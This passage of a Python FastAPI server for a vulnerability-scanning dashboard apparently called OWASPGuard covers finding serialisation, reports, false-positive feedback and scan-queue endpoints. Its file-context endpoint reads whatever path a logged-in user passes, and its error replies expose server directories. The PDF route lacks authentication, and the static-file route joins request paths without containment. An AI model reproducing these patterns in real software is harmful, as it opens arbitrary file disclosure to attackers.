    if any(k in vt for k in ['hardcoded', 'secret', 'credential', 'api_key', 'token', 'aws_key', 'private_key', 'high_entropy', 'high-entropy']):
        return 'hardcoded_credential'
    if any(k in vt for k in ['sql_injection', 'sqli', 'nosql']):
        return 'sql_injection'
    if any(k in vt for k in ['command_injection', 'cmdi', 'os_command', 'code_injection', 'unsafe_eval']):
        return 'code_injection'
    if any(k in vt for k in ['xss', 'cross_site', 'cross-site']):
        return 'xss'
    if any(k in vt for k in ['weak_hash', 'weak_crypto', 'weak_encryption', 'weak encryption']):
        return 'weak_crypto'
    if any(k in vt for k in ['path_traversal', 'directory_traversal']):
        return 'path_traversal'
    if any(k in vt for k in ['ssrf', 'internal_network', 'internal network']):
        return 'ssrf'
    if any(k in vt for k in ['insufficient_logging', 'missing_security_logging', 'insufficient logging']):
        return 'logging_failure'
    if any(k in vt for k in ['http_used', 'http used', 'insecure_transport', 'insecure transport']):
        return 'insecure_transport'
    return vt


# ─── Live context enrichment ─────────────────────────────────────────────────

_CONTEXT_LINES = 8   # lines before and after the vulnerable line

# Directories to try when resolving a relative file_path.
# Populated lazily so import-time penalties are avoided.
_BASE_DIRS: list[Path] | None = None


def _get_base_dirs() -> list[Path]:
    """Return a priority-ordered list of directories to use as bases for
    resolving relative file paths stored in the database."""
    global _BASE_DIRS
    if _BASE_DIRS is not None:
        return _BASE_DIRS

    import os
    cwd = Path(os.getcwd())          # wherever `uvicorn` was launched from
    server_dir = Path(__file__).parent.parent   # OWASPGuard/
    project_dir = server_dir.parent             # Desktop/Major 2/OWASPGuard/

    # Deduplicate while preserving order
    seen, bases = set(), []
    for d in [cwd, server_dir, project_dir, project_dir.parent]:
        if str(d) not in seen:
            seen.add(str(d))
            bases.append(d)
    _BASE_DIRS = bases
    return _BASE_DIRS


def _resolve_file_path(file_path: str) -> Path | None:
    """
    Resolve `file_path` to an existing Path.
    FAST: only tries absolute path then known base dirs — NO rglob.
    """
    if not file_path:
        return None
    p = Path(file_path)
    if p.exists():
        return p
    for base in _get_base_dirs():
        try:
            candidate = base / file_path
            if candidate.exists():
                return candidate
        except Exception:
            pass

    # 3. Resolve `venv311/...` style paths — look for matching venv dirs
    parts = Path(file_path).parts
    if parts:
        filename = parts[-1]
        # Try every base dir's subdirs named like 'venv*', 'site-packages', etc.
        for base in _get_base_dirs():
            try:
                for match in base.rglob(file_path):
                    if match.is_file():
                        return match
            except Exception:
                pass

    return None


def _count_real_lines(text: str) -> int:
    """Return the number of non-blank, non-marker lines in a context string."""
    import re as _re
    stripped = _re.sub(r'^(>>>[> ]*|>[> ]*)', '', text, flags=_re.MULTILINE)
    return sum(1 for l in stripped.splitlines() if l.strip())


def _enrich_context_window(file_path: str, line_number: int) -> str:
    """
    Read the source file from disk and return ±_CONTEXT_LINES lines around
    `line_number`.  Returns empty string if the file cannot be found.
    """
    if not file_path or not line_number:
        return ""
    try:
        p = _resolve_file_path(file_path)
        if p is None:
            return ""
        content = p.read_text(encoding="utf-8", errors="ignore")
        lines   = content.splitlines()
        n       = len(lines)
        idx     = line_number - 1
        if idx < 0 or idx >= n:
            return ""
        start = max(0, idx - _CONTEXT_LINES)
        end   = min(n - 1, idx + _CONTEXT_LINES)
        return "\n".join(lines[start : end + 1])
    except Exception:
        return ""


def _finding_to_dict(f: Finding) -> dict:
    """
    Fast serializer — returns raw DB values as-is.
    Live file enrichment is intentionally NOT done here because this function
    is called for every finding in bulk queries (dashboard, lists, etc.).
    Use _enrich_single(finding_dict) to add live context for a single finding.
    """
    return {
        "id": f.id,
        "repo_id": f.repo_id,
        "file_path": f.file_path,
        "line_number": f.line_number,
        "code_snippet": f.code_snippet,
        "context_window": f.context_window or f.code_snippet or "",
        "vuln_type": f.vuln_type,
        "description": f.description,
        "owasp_category": f.owasp_category,
        "cwe_id": f.cwe_id,
        "cve_id": f.cve_id,
        "severity": f.severity,
        "severity_score": f.severity_score,
        "cvss_score": f.cvss_score,
        "exposure_tier": f.exposure_tier,
        "status": f.status.value if f.status else "OPEN",
        "first_detected": f.first_detected.isoformat() if f.first_detected else None,
        "last_seen": f.last_seen.isoformat() if f.last_seen else None,
        "scan_type": f.scan_type,
        "rule_id": f.rule_id,
        "ml_confidence": f.ml_confidence,
        "ai_verdict": f.ai_verdict,
        "ai_confidence": f.ai_confidence,
        "gnn_score": f.gnn_score,
        "ai_reasoning": f.ai_reasoning,
        "ai_evidence": f.ai_evidence or [],
        "ai_cot_answers": f.ai_cot_answers or {},
        "verification_status": f.verification_status or "UNVERIFIED",
        "remediation": f.remediation,
        "exploit_example": f.exploit_example,
        "secure_fix": f.secure_fix,
        "package": f.package,
        "version": f.version,
        "exploit_analysis": f.exploit_analysis,
        "exploit_confirmed": f.exploit_confirmed,
        "ignore_category": f.ignore_category.value if f.ignore_category else None,
        "ignore_reason": f.ignore_reason,
        "ignored_by": f.ignored_by,
        "ignored_at": f.ignored_at.isoformat() if f.ignored_at else None,
    }


def _enrich_single(d: dict) -> dict:
    """
    Enrich a single finding dict with live file context.
    Called ONLY for the single-finding detail endpoint — never in bulk queries.
    """
    cw = d.get("context_window") or ""
    needs_enrich = not cw.strip() or _count_real_lines(cw) < 3
    if needs_enrich and d.get("file_path") and d.get("line_number"):
        live = _enrich_context_window(d["file_path"], d["line_number"])
        if live.strip():
            d = dict(d)   # shallow copy so we don't mutate the original
            d["context_window"] = live
    if not d.get("context_window"):
        d = dict(d)
        d["context_window"] = d.get("code_snippet") or ""
    return d


# ── On-demand file context endpoint ───────────────────────────────────────────

@app.get("/api/files/context")
def get_file_context(
    file_path: str = Query(..., description="Absolute or relative path to the source file"),
    line: int      = Query(..., description="1-based vulnerable line number"),
    window: int    = Query(8,   description="Lines of context before and after", ge=1, le=50),
    current_user: User = Depends(get_current_user),
):
    """
    Return a context window of `window` lines around `line` from `file_path`.
    Handles both absolute paths and paths relative to the project root.
    """
    p = _resolve_file_path(file_path)
    if p is None:
        raise HTTPException(
            status_code=404,
            detail=f"File not found: {file_path!r}. Tried {[str(b) for b in _get_base_dirs()]}"
        )
    try:
        content = p.read_text(encoding="utf-8", errors="ignore")
        lines   = content.splitlines()
        n       = len(lines)
        idx     = line - 1
        if idx < 0 or idx >= n:
            raise HTTPException(
                status_code=400,
                detail=f"Line {line} out of range (file has {n} lines)"
            )
        start = max(0, idx - window)
        end   = min(n - 1, idx + window)
        return {
            "file_path":   str(p),
            "line_number": line,
            "start_line":  start + 1,
            "end_line":    end   + 1,
            "total_lines": n,
            "context":     "\n".join(lines[start : end + 1]),
        }
    except HTTPException:
        raise
    except Exception as exc:
        raise HTTPException(status_code=500, detail=str(exc))


# ============================= ANALYTICS / STATS ===========================

@app.get("/api/stats")
def get_stats(
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    # _fp_base_query already excludes FIXED, IGNORED, and FP findings
    base = _fp_base_query(db)
    total = base.count()  # All are OPEN after the base filter
    repos = db.query(Repository).count()
    scans = db.query(Scan).count()

    sev_counts = {}
    for sev in ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]:
        sev_counts[sev] = base.filter(Finding.severity == sev).count()

    return {
        "total_findings": total,
        "open_findings": total,
        "total_repos": repos,
        "total_scans": scans,
        "high_severity": sev_counts.get("CRITICAL", 0) + sev_counts.get("HIGH", 0),
        "by_severity": sev_counts,
    }


@app.get("/api/analytics")
def get_analytics(
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    # Use FP-filtered queries
    base = _fp_base_query(db)

    # Severity distribution (excluding FP >79%)
    sev_dist = {}
    for sev in ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]:
        sev_dist[sev] = base.filter(Finding.severity == sev).count()

    # Vulns over time (by scan)
    scans = db.query(Scan).order_by(Scan.finished_at).all()
    over_time = [
        {
            "scan_id": s.id,
            "date": s.finished_at.isoformat() if s.finished_at else None,
            "total": s.total_vulns,
            "source": s.scan_source,
        }
        for s in scans
    ]

    # Status distribution — only OPEN findings (FIXED/IGNORED excluded at base query level)
    status_dist = {
        "OPEN": base.count(),
    }

    return {
        "severity_distribution": sev_dist,
        "vulnerabilities_over_time": over_time,
        "status_distribution": status_dist,
    }


# ============================= AUDIT LOG ===================================

@app.get("/api/audit-log")
def get_audit_log(
    event_type: Optional[str] = Query(None),
    finding_id: Optional[int] = Query(None),
    limit: int = Query(50, ge=1, le=500),
    offset: int = Query(0, ge=0),
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    q = db.query(VulnerabilityEvent)
    if event_type:
        q = q.filter(VulnerabilityEvent.event_type == event_type)
    if finding_id:
        q = q.filter(VulnerabilityEvent.finding_id == finding_id)
    total = q.count()
    events = q.order_by(VulnerabilityEvent.timestamp.desc()).offset(offset).limit(limit).all()
    return {
        "total": total,
        "events": [
            {
                "id": e.id,
                "finding_id": e.finding_id,
                "event_type": e.event_type.value if e.event_type else None,
                "user_id": e.user_id,
                "username": e.user.username if e.user else None,
                "timestamp": e.timestamp.isoformat() if e.timestamp else None,
                "notes": e.notes,
                "vuln_type": e.finding.vuln_type if e.finding else None,
                "file_path": e.finding.file_path if e.finding else None,
            }
            for e in events
        ],
    }


# ============================= PDF REPORT ==================================

@app.post("/api/report/pdf")
async def generate_pdf_report(request: PdfReportRequest, background_tasks: BackgroundTasks) -> FileResponse:
    try:
        tmp_dir = tempfile.mkdtemp(prefix="owaspguard_pdf_")
        generator = PDFReportGenerator()
        safe_results = _make_json_safe(request.results)
        pdf_path = generator.generate(safe_results, output_dir=tmp_dir)
        background_tasks.add_task(shutil.rmtree, tmp_dir, ignore_errors=True)
        return FileResponse(path=pdf_path, media_type="application/pdf", filename=Path(pdf_path).name)
    except Exception as exc:
        raise HTTPException(status_code=500, detail=f"PDF generation failed: {exc}")


# ──────────────────────────────────────────────────────────────────────────────
# SARIF 2.1.0 Export  (GitHub Code Scanning / Azure DevOps / GitLab SAST)
# ──────────────────────────────────────────────────────────────────────────────
@app.get("/api/report/sarif")
async def export_sarif(
    scan_id:    Optional[int] = None,
    repo_id:    Optional[int] = None,
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    """Export findings as SARIF 2.1.0.

    Query params (at least one required):
        scan_id  — export findings from a specific scan
        repo_id  — export all open findings for a repository

    Returns: application/sarif+json
    """
    from reporting.sarif_report import generate_sarif

    if not scan_id and not repo_id:
        raise HTTPException(status_code=400, detail="Provide scan_id or repo_id")

    q = db.query(Finding)
    if scan_id:
        scan = db.query(Scan).filter(Scan.id == scan_id).first()
        if not scan:
            raise HTTPException(status_code=404, detail="Scan not found")
        q = q.join(scan_findings, Finding.id == scan_findings.c.finding_id) \
             .filter(scan_findings.c.scan_id == scan_id)
    elif repo_id:
        repo = db.query(Repository).filter(Repository.id == repo_id).first()
        if not repo:
            raise HTTPException(status_code=404, detail="Repository not found")
        q = q.join(scan_findings, Finding.id == scan_findings.c.finding_id) \
             .join(Scan, Scan.id == scan_findings.c.scan_id) \
             .filter(Scan.repository_id == repo_id)

    rows = q.all()
    findings_dicts = [
        {
            "rule_id":          r.rule_id,
            "vuln_type":        r.vuln_type,
            "severity":         r.severity,
            "owasp_category":   r.owasp_category,
            "description":      r.description,
            "file_path":        r.file_path,
            "line_number":      r.line_number,
            "line_content":     r.line_content,
            "remediation":      r.remediation,
            "recommendation":   r.recommendation,
            "severity_score":   r.severity_score,
            "ai_verdict":       r.ai_verdict,
            "ai_confidence":    r.ai_confidence,
            "ai_reasoning":     r.ai_reasoning,
            "gnn_score":        r.gnn_score,
            "cve_id":           r.cve_id,
            "package":          r.package,
            "scan_type":        r.scan_type,
            "suppressed":       r.status.value == "IGNORED" if r.status else False,
        }
        for r in rows
    ]

    repo_url = ""
    if repo_id:
        _repo = db.query(Repository).filter(Repository.id == repo_id).first()
        if _repo:
            repo_url = _repo.url or ""

    sarif_doc = generate_sarif(findings_dicts, repo_url=repo_url)

    from fastapi.responses import Response
    return Response(
        content=json.dumps(sarif_doc, indent=2, ensure_ascii=False),
        media_type="application/sarif+json",
        headers={
            "Content-Disposition": f"attachment; filename=owaspguard-scan{scan_id or repo_id}.sarif"
        },
    )


# ============================= STATIC FILES ================================

_repo_root = _outer_dir  # outer: .../OWASPGuard
_candidates = [
    _inner_dir / "frontend" / "dist",   # .../OWASPGuard/OWASPGuard/frontend/dist
    Path(_repo_root) / "frontend" / "dist",
    _inner_dir / "web",
]
static_dir = next(
    (d for d in _candidates if d.exists() and (d / "index.html").exists()), None
)
# NOTE: The SPA catch-all route (/{full_path:path}) is intentionally registered
# at the BOTTOM of this file, after all API routes. FastAPI matches routes in
# registration order — placing it here would shadow all routes defined below.





def main():
    import uvicorn
    uvicorn.run("OWASPGuard.api.server:app", host="0.0.0.0", port=8000, reload=True)


if __name__ == "__main__":
    main()


# ===========================================================================
# FP Feedback Loop API
# ===========================================================================

@app.get("/api/fp-feedback/metrics")
def fp_feedback_metrics(
    db: Session = Depends(get_db),
    current_user: User = Depends(require_admin),
):
    """FP feedback metrics: per-rule rates, trend, suppressed patterns, retrain history."""
    return get_fp_metrics(db) if _FP_ENGINE_AVAILABLE else {"error": "FP engine not available"}


@app.get("/api/gnn/training-progress")
def gnn_training_progress(current_user: User = Depends(require_admin)):
    """
    Real-time GNN training progress.
    Polls the in-memory progress state updated per-epoch by gnn_trainer.py.
    """
    try:
        from core.gnn_trainer import get_training_progress
        return get_training_progress()
    except Exception as exc:
        return {"is_running": False, "phase": "unavailable", "error": str(exc)}


@app.post("/api/gnn/trigger-training")
def gnn_trigger_training(current_user: User = Depends(require_admin)):
    """Manually trigger a GNN training run from the UI."""
    try:
        from core.gnn_trainer import get_training_progress, train_from_feedback
        prog = get_training_progress()
        if prog.get("is_running"):
            return {"status": "already_running", "phase": prog.get("phase")}

        # Count total labels for the trigger
        db = next(get_db())
        try:
            from api.db import FPFeedback, FPPattern, Finding
            n = (
                db.query(FPFeedback).count()
                + db.query(FPPattern).filter_by(auto_suppressed=True).count()
                + db.query(Finding).filter(
                    Finding.ai_verdict.in_(["TRUE_POSITIVE", "FALSE_POSITIVE"])
                ).count()
            )
        finally:
            db.close()

        t = threading.Thread(
            target=train_from_feedback, args=(n,), daemon=True, name="gnn-manual-train"
        )
        t.start()
        log.info("[GNN] Manual training run triggered by admin (labels=%d)", n)
        return {"status": "started", "label_count": n}
    except Exception as exc:
        raise HTTPException(status_code=500, detail=str(exc))



@app.get("/api/fp-feedback/patterns")
def fp_feedback_patterns(
    limit: int = 50,
    only_candidates: bool = False,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_admin),
):
    """List learned FP patterns (paginated)."""
    q = db.query(FPPattern)
    if only_candidates:
        q = q.filter_by(whitelist_candidate=True, whitelist_approved=False)
    patterns = q.order_by(FPPattern.dismiss_count.desc()).limit(limit).all()
    return [
        {
            "fingerprint":       p.fingerprint,
            "rule_id":           p.rule_id,
            "file_extension":    p.file_extension,
            "ast_node_type":     p.ast_node_type,
            "dismiss_count":     p.dismiss_count,
            "repo_count":        p.repo_count,
            "confidence_decay":  p.confidence_decay,
            "auto_suppressed":   p.auto_suppressed,
            "whitelist_candidate": p.whitelist_candidate,
            "whitelist_approved":  p.whitelist_approved,
            "example_code":      p.example_code,
            "first_seen":        p.first_seen.isoformat() if p.first_seen else None,
            "last_seen":         p.last_seen.isoformat() if p.last_seen else None,
        }
        for p in patterns
    ]


@app.post("/api/fp-feedback/patterns/{fingerprint}/promote")
def fp_promote_to_whitelist(
    fingerprint: str,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_admin),
):
    """Admin: approve a pattern for the global whitelist (always suppressed)."""
    p = db.query(FPPattern).filter_by(fingerprint=fingerprint).first()
    if not p:
        raise HTTPException(404, "Pattern not found")
    p.whitelist_approved    = True
    p.whitelist_approved_by = current_user.id
    p.whitelist_approved_at = datetime.now(timezone.utc)
    p.auto_suppressed       = True   # ensure suppression is active
    db.commit()
    log.info("[FPFeedback] Pattern whitelisted by %s: rule=%s fp=%s…", current_user.username, p.rule_id, fingerprint[:12])
    return {"message": "Pattern added to global whitelist", "fingerprint": fingerprint}


@app.post("/api/fp-feedback/patterns/{fingerprint}/reject")
def fp_reject_whitelist(
    fingerprint: str,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_admin),
):
    """Admin: reject a whitelist promotion candidate (keeps auto-suppress, not globally whitelisted)."""
    p = db.query(FPPattern).filter_by(fingerprint=fingerprint).first()
    if not p:
        raise HTTPException(404, "Pattern not found")
    p.whitelist_candidate = False
    db.commit()
    return {"message": "Whitelist promotion rejected", "fingerprint": fingerprint}


@app.delete("/api/fp-feedback/patterns/{fingerprint}/unsuppress")
def fp_unsuppress_pattern(
    fingerprint: str,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_admin),
):
    """Admin: reverse auto-suppression for a pattern (useful if suppression was incorrect)."""
    p = db.query(FPPattern).filter_by(fingerprint=fingerprint).first()
    if not p:
        raise HTTPException(404, "Pattern not found")
    p.auto_suppressed       = False
    p.whitelist_approved    = False
    p.whitelist_candidate   = False
    p.suppressed_at         = None
    p.confidence_decay      = 0.0
    db.commit()
    log.info("[FPFeedback] Pattern un-suppressed by %s: fp=%s…", current_user.username, fingerprint[:12])
    return {"message": "Pattern suppression removed", "fingerprint": fingerprint}


@app.get("/api/fp-feedback/retrain-history")
def fp_retrain_history(
    limit: int = 10,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_admin),
):
    """Audit log of GNN retraining runs."""
    runs = db.query(FPRetrainRun).order_by(FPRetrainRun.triggered_at.desc()).limit(limit).all()
    return [
        {
            "triggered_at":  r.triggered_at.isoformat(),
            "training_size": r.training_size,
            "f1_before":     r.f1_before,
            "f1_after":      r.f1_after,
            "model_swapped": r.model_swapped,
            "duration_s":    r.duration_s,
            "notes":         r.notes,
        }
        for r in runs
    ]


# ===========================================================================
# Scan Queue API  (Feature 1)
# ===========================================================================

@app.get("/api/scan-queue/status")
def scan_queue_status(
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    """
    Live queue snapshot:
      - counts: status breakdown
      - entries: last 50 actual queue entries (PENDING/RUNNING/DONE/FAILED/SKIPPED)
      - upcoming: repos that are due for scanning but not yet in the queue
      - repos_summary: total repos + scan state for all repos
    """
    counts = {s.value: 0 for s in ScanQueueStatus}
    for s in ScanQueueStatus:
        counts[s.value] = db.query(ScanQueueEntry).filter(ScanQueueEntry.status == s).count()

    # Last 50 queue entries (all statuses), newest first
    recent = (
        db.query(ScanQueueEntry)
        .order_by(ScanQueueEntry.enqueued_at.desc())
        .limit(50)
        .all()
    )

    def _fmt(e):
        repo_name = e.repository.name if e.repository else f"repo#{e.repo_id}"
        return {
            "id":              e.id,
            "repo_id":         e.repo_id,
            "repo_name":       repo_name,
            "status":          e.status.value,
            "priority":        e.priority,
            "enqueued_at":     e.enqueued_at.isoformat()  if e.enqueued_at  else None,
            "started_at":      e.started_at.isoformat()   if e.started_at   else None,
            "finished_at":     e.finished_at.isoformat()  if e.finished_at  else None,
            "retry_count":     e.retry_count,
            "max_retries":     e.max_retries,
            "last_error":      e.last_error,
            "commit_hash":     e.commit_hash,
            "scan_duration_s": e.scan_duration_s,
            "triggered_by":    e.triggered_by,
            "next_retry_at":   e.next_retry_at.isoformat() if getattr(e, 'next_retry_at', None) else None,
        }

    # Repos NOT currently in queue — compute "upcoming" schedule
    now = datetime.now(timezone.utc)
    active_repo_ids = {
        row.repo_id
        for row in db.query(ScanQueueEntry.repo_id).filter(
            ScanQueueEntry.status.in_([ScanQueueStatus.PENDING, ScanQueueStatus.RUNNING])
        ).all()
    }

    all_repos = db.query(Repository).all()
    upcoming = []
    for repo in all_repos:
        if repo.id in active_repo_ids:
            continue  # already queued

        interval = repo.scan_interval or 28800  # default 8h
        if repo.last_scan is None:
            # Never scanned — due immediately
            due_in_s = 0
            overdue  = True
        else:
            last = repo.last_scan
            if last.tzinfo is None:
                last = last.replace(tzinfo=timezone.utc)
            elapsed = (now - last).total_seconds()
            due_in_s = max(0, interval - elapsed)
            overdue  = elapsed >= interval

        upcoming.append({
            "repo_id":       repo.id,
            "repo_name":     repo.name,
            "last_scan":     repo.last_scan.isoformat() if repo.last_scan else None,
            "scan_interval": interval,
            "due_in_s":      round(due_in_s),
            "overdue":       overdue,
            "has_github":    bool(repo.url and "github.com" in (repo.url or "")),
        })

    # Sort: overdue first, then by due_in_s ascending
    upcoming.sort(key=lambda r: (not r["overdue"], r["due_in_s"]))

    return {
        "counts":   counts,
        "entries":  [_fmt(e) for e in recent],
        "upcoming": upcoming[:30],   # cap at 30
        "total_repos": len(all_repos),
    }



@app.post("/api/scan-queue/repos/{repo_id}/enqueue")
def scan_queue_force_enqueue(
    repo_id: int,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_admin),
):
    """Admin: force-enqueue a repo immediately (priority=1 — front of queue)."""
    repo = db.query(Repository).filter(Repository.id == repo_id).first()
    if not repo:
        raise HTTPException(404, "Repository not found")

    existing = (
        db.query(ScanQueueEntry)
        .filter(
            ScanQueueEntry.repo_id == repo_id,
            ScanQueueEntry.status.in_([ScanQueueStatus.PENDING, ScanQueueStatus.RUNNING]),
        )
        .first()
    )
    if existing:
        return {"message": "Already queued", "entry_id": existing.id, "status": existing.status.value}

    entry = ScanQueueEntry(
        repo_id      = repo_id,
        status       = ScanQueueStatus.PENDING,
        priority     = 1,
        enqueued_at  = datetime.now(timezone.utc),
        triggered_by = f"user:{current_user.username}",
    )
    db.add(entry)
    db.commit()
    db.refresh(entry)
    log.info("[ScanQueue] Force-enqueued repo %s by %s", repo.name, current_user.username)
    return {"message": "Enqueued", "entry_id": entry.id}


@app.delete("/api/scan-queue/entries/{entry_id}")
def scan_queue_cancel(
    entry_id: int,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_admin),
):
    """Admin: cancel a PENDING queue entry."""
    entry = db.query(ScanQueueEntry).filter(ScanQueueEntry.id == entry_id).first()
    if not entry:
        raise HTTPException(404, "Queue entry not found")
    if entry.status != ScanQueueStatus.PENDING:
        raise HTTPException(400, f"Cannot cancel entry with status {entry.status.value}")
    db.delete(entry)
    db.commit()
    return {"message": "Entry cancelled", "entry_id": entry_id}


@app.post("/api/scan-queue/reset-stuck")
def scan_queue_reset_stuck(
    db: Session = Depends(get_db),
    current_user: User = Depends(require_admin),
):
    """Admin: reset all RUNNING entries to PENDING.

    Use this when the server was restarted mid-scan and entries are permanently
    stuck in RUNNING state (the processor only looks for PENDING entries).
    """
    stale = (
        db.query(ScanQueueEntry)
        .filter(ScanQueueEntry.status == ScanQueueStatus.RUNNING)
        .all()
    )
    reset_count = 0
    for e in stale:
        e.status     = ScanQueueStatus.PENDING
        e.started_at = None
        reset_count += 1
    db.commit()
    log.info("[ScanQueue] Admin %s reset %d stuck RUNNING entries to PENDING",
             current_user.username, reset_count)
    return {"message": f"Reset {reset_count} stuck entries to PENDING", "reset_count": reset_count}


@app.get("/api/scan-queue/history")
def scan_queue_history(
    limit: int = 50,
    repo_id: Optional[int] = None,
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    """Paginated history of completed/failed/skipped queue entries."""
    q = (
        db.query(ScanQueueEntry)
        .filter(ScanQueueEntry.status.in_([
            ScanQueueStatus.DONE, ScanQueueStatus.FAILED, ScanQueueStatus.SKIPPED,
        ]))
        .order_by(ScanQueueEntry.finished_at.desc())
    )
    if repo_id is not None:
        q = q.filter(ScanQueueEntry.repo_id == repo_id)
    entries = q.limit(min(limit, 200)).all()
    return [
        {
            "id":              e.id,
            "repo_id":         e.repo_id,
            "repo_name":       e.repository.name if e.repository else f"repo#{e.repo_id}",
            "status":          e.status.value,
            "enqueued_at":     e.enqueued_at.isoformat()  if e.enqueued_at  else None,
            "started_at":      e.started_at.isoformat()   if e.started_at   else None,
            "finished_at":     e.finished_at.isoformat()  if e.finished_at  else None,
            "commit_hash":     e.commit_hash,
            "scan_duration_s": e.scan_duration_s,
            "retry_count":     e.retry_count,
            "last_error":      e.last_error,
            "triggered_by":    e.triggered_by,
        }
        for e in entries
    ]


# ===========================================================================
# SPA Catch-All — MUST be registered last so all /api/* routes take priority
# ===========================================================================
# FastAPI matches routes in registration order. The wildcard /{full_path:path}
# would shadow any route registered after it, so it belongs at the very end.
if static_dir:
    @app.get("/{full_path:path}")
    async def serve_spa(full_path: str):
        # Never serve HTML for API paths — let FastAPI return 404 naturally
        if full_path.startswith("api/"):
            from fastapi import HTTPException
            raise HTTPException(status_code=404, detail=f"API endpoint not found: /{full_path}")
        
        # Avoid serving index.html for missing static assets / media files
        is_asset = (
            full_path.startswith("assets/") or
            any(full_path.endswith(ext) for ext in [".js", ".css", ".png", ".jpg", ".jpeg", ".gif", ".svg", ".ico", ".woff", ".woff2", ".ttf"])
        )
        file_path = static_dir / full_path
        if file_path.exists() and file_path.is_file():
            suffix = file_path.suffix.lower()
            is_hashed = suffix in (".js", ".css", ".woff2") and "-" in file_path.stem
            headers = (
                {"Cache-Control": "public, max-age=31536000, immutable"}
                if is_hashed
                else {"Cache-Control": "no-cache, no-store, must-revalidate"}
            )
            return FileResponse(str(file_path), headers=headers)
        
        if is_asset:
            from fastapi import HTTPException
            raise HTTPException(status_code=404, detail="Asset not found")

        # SPA fallback — serve index.html for client-side routes
        return FileResponse(
            str(static_dir / "index.html"),
            headers={
                "Cache-Control": "no-cache, no-store, must-revalidate",
                "Pragma":        "no-cache",
                "Expires":       "0",
            },
        )
